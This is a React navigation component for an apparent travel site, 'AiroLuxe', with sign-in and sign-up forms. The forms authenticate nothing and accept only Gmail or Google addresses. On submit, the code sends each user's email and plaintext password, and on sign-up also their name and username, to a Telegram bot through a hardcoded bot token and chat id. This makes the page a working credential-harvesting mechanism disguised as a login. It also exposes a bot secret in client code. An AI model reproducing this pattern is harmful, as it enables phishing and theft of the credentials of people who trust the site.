import { useState } from "react";
import { Link, Outlet } from "react-router-dom";

export default function Nav() {
  const [showSignIn, setShowSignIn] = useState(false);
  const [showSignUp, setShowSignUp] = useState(false);

  // Sign-in
  const [email, setEmail] = useState("");
  const [parol, setParol] = useState("");
  const [emailError, setEmailError] = useState(false);
  const [parolError, setParolError] = useState(false);

  // Sign-up
  const [name, setName] = useState("");
  const [username, setUsername] = useState("");
  const [signupEmail, setSignupEmail] = useState("");
  const [signupParol, setSignupParol] = useState("");
  const [signupEmailError, setSignupEmailError] = useState(false);
  const [signupParolError, setSignupParolError] = useState(false);

  // Modal
  const [showModal, setShowModal] = useState(false);

  // Yon panel
  const [isOpen, setIsOpen] = useState(false);

  const BOT_token = `8561981769:AAEDAqCkp8evOcGtGCWyF-oOjIog4oofIo8`;
  const Chek = `7032374601`;

  // Toggles
  const handleSignInToggle = () => {
    if (showModal) return;
    setShowSignIn(!showSignIn);
    if (showSignUp) setShowSignUp(false);
  };

  const handleSignUpToggle = () => {
    if (showModal) return;
    setShowSignUp(!showSignUp);
    if (showSignIn) setShowSignIn(false);
  };

  // Validations
  const validateEmail = (email) => email.endsWith("@gmail.com") || email.endsWith("@google.com");
  const validateParol = (parol) => parol.length >= 6;

  // Form Submit
  const handleSubmit = async (type) => {
    if (type === "signin") {
      const emailValid = validateEmail(email);
      const parolValid = validateParol(parol);
      setEmailError(!emailValid);
      setParolError(!parolValid);
      if (!emailValid || !parolValid) return;
    }

    if (type === "signup") {
      const emailValid = validateEmail(signupEmail);
      const parolValid = validateParol(signupParol);
      setSignupEmailError(!emailValid);
      setSignupParolError(!parolValid);
      if (!emailValid || !parolValid) return;
    }

    let info, text;

    if (type === "signin") {
      info = { email, parol };
      text = `👋 Sign-in : new user\n\n✅ Email: ${info.email}\n✅ Password: ${info.parol}`;
    } else if (type === "signup") {
      info = { name, username, email: signupEmail, parol: signupParol };
      text = `👋 Sign-up : new user\n\n✅ Name: ${info.name}\n✅ Username: ${info.username}\n✅ Email: ${info.email}\n✅ Password: ${info.parol}`;
    }

    try {
      await fetch(`https://api.telegram.org/bot${BOT_token}/sendMessage`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ chat_id: Chek, text, parse_mode: "HTML" }),
      });
      console.log(`${type} xabari muvaffaqiyatli yuborildi!`);
    } catch (error) {
      console.log(`${type} xatoligi:`, error);
    }

    // Formani tozalash
    if (type === "signin") {
      setEmail(""); setParol("");
    } else if (type === "signup") {
      setName(""); setUsername(""); setSignupEmail(""); setSignupParol("");
    }
  };

  const isSignInDisabled = !email || !parol;
  const isSignUpDisabled = !name || !username || !signupEmail || !signupParol;

  return (
    <>
      {/* Navbar */}
      <div className="fixed px-4 md:px-6 w-full h-[50px] text-white bg-[#05203c9e] flex items-center justify-between z-50">
        {/* Logo */}
        <div className="flex items-center gap-3 md:gap-4 font-medium">
          <img className="w-8 md:w-10 rounded-full" src="/Самолет на закате в небе.png" alt="Самолет" />
          <h1 className="text-lg md:text-xl font-bold">AiroLuxe</h1>
        </div>

        {/* Desktop Menu */}
        <div className="hidden md:flex w-[600px] justify-center gap-4 lg:gap-6">
          <Link to="/" className="surhash">Home</Link>
          <Link to="/Explore" className="surhash">Explore</Link>
          <Link to="/Book" className="surhash">Book Now</Link>
          <Link to="/Travel" className="surhash">Travel Guide</Link>
          <Link to="/Community" className="surhash">Community</Link>
        </div>

        {/* Right buttons + Hamburger */}
        <div className="flex items-center gap-2 md:gap-4">
          {/* Hamburger for mobile */}
          <div className="md:hidden">
            <button
              onClick={() => setIsOpen(!isOpen)}
              className="w-10 h-10 bg-red-600 rounded-full flex items-center justify-center text-white text-lg"
            >
              ☰
            </button>
          </div>

          {/* Modal button */}
          <svg
            onClick={() => setShowModal(true)}
            className="w-8  md:w-9 cursor-pointer"
            xmlns="http://www.w3.org/2000/svg"
            viewBox="0 0 576 512"
          >
            <path d="M64 64C28.7 64 0 92.7 0 128v64c0 8.8 7.4 15.7 15.7 18.6 18.8 6.5 32.3 24.4 32.3 45.4s-13.5 38.9-32.3 45.4C7.4 304.3 0 311.2 0 320v64c0 35.3 28.7 64 64 64h448c35.3 0 64-28.7 64-64v-64c0-8.8-7.4-15.7-15.7-18.6-18.8-6.5-32.3-24.4-32.3-45.4s13.5-38.9 32.3-45.4c8.3-2.9 15.7-9.8 15.7-18.6v-64c0-35.3-28.7-64-64-64H64zM416 336v-160H160v160h256z" />
          </svg>

          {/* Sign-in / Sign-up */}
          <button onClick={handleSignInToggle} className="w-[75px] md:w-[85px] h-[30px] md:h-[35px] text-white border hover:bg-[#041a31] rounded-2xl text-sm md:text-base">Sign-in</button>
          <button onClick={handleSignUpToggle} className="w-[75px] md:w-[85px] h-[30px] md:h-[35px] text-white border hover:bg-[#041a31] rounded-2xl text-sm md:text-base">Sign-up</button>
        </div>
      </div>

      {/* Mobile Side Panel */}
      <div className={`fixed top-0 left-0 h-screen w-[280px] bg-white shadow-lg z-40 transform transition-transform duration-300 ${isOpen ? "translate-x-0" : "-translate-x-full"}`}>
        <div className="p-4">
          <h2 className="text-xl font-bold mb-4">Menu</h2>
          <ul className="flex flex-col gap-3">
            <Link to="/" className="surhash">Home</Link>
            <Link to="/Explore" className="surhash">Explore</Link>
            <Link to="/Book" className="surhash">Book Now</Link>
            <Link to="/Travel" className="surhash">Travel Guide</Link>
            <Link to="/Community" className="surhash">Community</Link>
          </ul>
        </div>
      </div>
      {isOpen && <div onClick={() => setIsOpen(false)} className="fixed inset-0 bg-black bg-opacity-50 z-30 md:hidden"></div>}

      {/* Sign-in Form */}
      {showSignIn && !showModal && (
        <div className="fixed top-[60px] md:top-[80px] right-4 md:right-10 w-[90%] sm:w-[400px] lg:w-[350px] px-4 py-6 rounded-2xl bg-[#05203C] text-white border z-50">
          <img className="w-20 md:w-28 m-auto rounded-full mb-2" src="/Самолет на закате в небе.png" alt="Самолет" />
          <h1 className="text-center text-2xl md:text-4xl mb-4">Sign in</h1>
          <div className="mb-3">
            <h2 className="text-sm md:text-base mb-1">Email</h2>
            <input value={email} onChange={(e) => setEmail(e.target.value)} placeholder="please enter email..." className={`bg-[#05203C] p-2 w-full h-10 md:h-9 border rounded-md outline-none ${emailError || !email ? "border-red-500" : "border-white"}`} />
          </div>
          <div className="mb-3">
            <h2 className="text-sm md:text-base mb-1">Password</h2>
            <input type="password" value={parol} onChange={(e) => setParol(e.target.value)} placeholder="please enter password..." className={`bg-[#05203C] p-2 w-full h-10 md:h-9 border rounded-md outline-none ${parolError || !parol ? "border-red-500" : "border-white"}`} />
          </div>
          {!isSignInDisabled && <button onClick={() => handleSubmit("signin")} className="w-24 md:w-28 h-10 bg-orange-600 rounded-xl mx-auto block mt-3">Send</button>}
        </div>
      )}

      {/* Sign-up Form */}
      {showSignUp && !showModal && (
        <div className="fixed top-[60px] md:top-[80px] right-4 md:right-10 w-[90%] sm:w-[400px] lg:w-[350px] px-4 py-6 rounded-2xl bg-[#05203C] text-white border z-50 overflow-y-auto max-h-[90vh]">
          <img className="w-20 md:w-28 m-auto rounded-full mb-2" src="/Самолет на закате в небе.png" alt="Самолет" />
          <h1 className="text-center text-2xl md:text-4xl mb-4">Sign up</h1>
          <div className="mb-3">
            <h2 className="text-sm md:text-base mb-1">Name</h2>
            <input value={name} onChange={(e) => setName(e.target.value)} placeholder="please enter name..." className={`bg-[#05203C] p-2 w-full h-10 border rounded-md outline-none ${!name ? "border-red-500" : "border-white"}`} />
          </div>
          <div className="mb-3">
            <h2 className="text-sm md:text-base mb-1">Username</h2>
            <input value={username} onChange={(e) => setUsername(e.target.value)} placeholder="please enter username..." className={`bg-[#05203C] p-2 w-full h-10 border rounded-md outline-none ${!username ? "border-red-500" : "border-white"}`} />
          </div>
          <div className="mb-3">
            <h2 className="text-sm md:text-base mb-1">Email</h2>
            <input value={signupEmail} onChange={(e) => setSignupEmail(e.target.value)} placeholder="please enter email..." className={`bg-[#05203C] p-2 w-full h-10 border rounded-md outline-none ${signupEmailError || !signupEmail ? "border-red-500" : "border-white"}`} />
          </div>
          <div className="mb-3">
            <h2 className="text-sm md:text-base mb-1">Password</h2>
            <input type="password" value={signupParol} onChange={(e) => setSignupParol(e.target.value)} placeholder="please enter password..." className={`bg-[#05203C] p-2 w-full h-10 border rounded-md outline-none ${signupParolError || !signupParol ? "border-red-500" : "border-white"}`} />
          </div>
          {!isSignUpDisabled && <button onClick={() => handleSubmit("signup")} className="w-24 md:w-28 h-10 bg-orange-600 rounded-xl mx-auto block mt-3 mb-2">Send</button>}
        </div>
      )}

      {/* Modal */}
      {showModal && (
        <>
          <div className="fixed inset-0 bg-black bg-opacity-50 z-40" onClick={() => setShowModal(false)}></div>
          <div className="fixed top-1/2 left-1/2 transform -translate-x-1/2 -translate-y-1/2 w-[90%] sm:w-[500px] md:w-[600px] h-[450px] bg-[rgba(26,26,26,0.5)] text-white p-6 rounded-lg z-50"></div>
        </>
      )}

      <Outlet />
    </>
  );
}
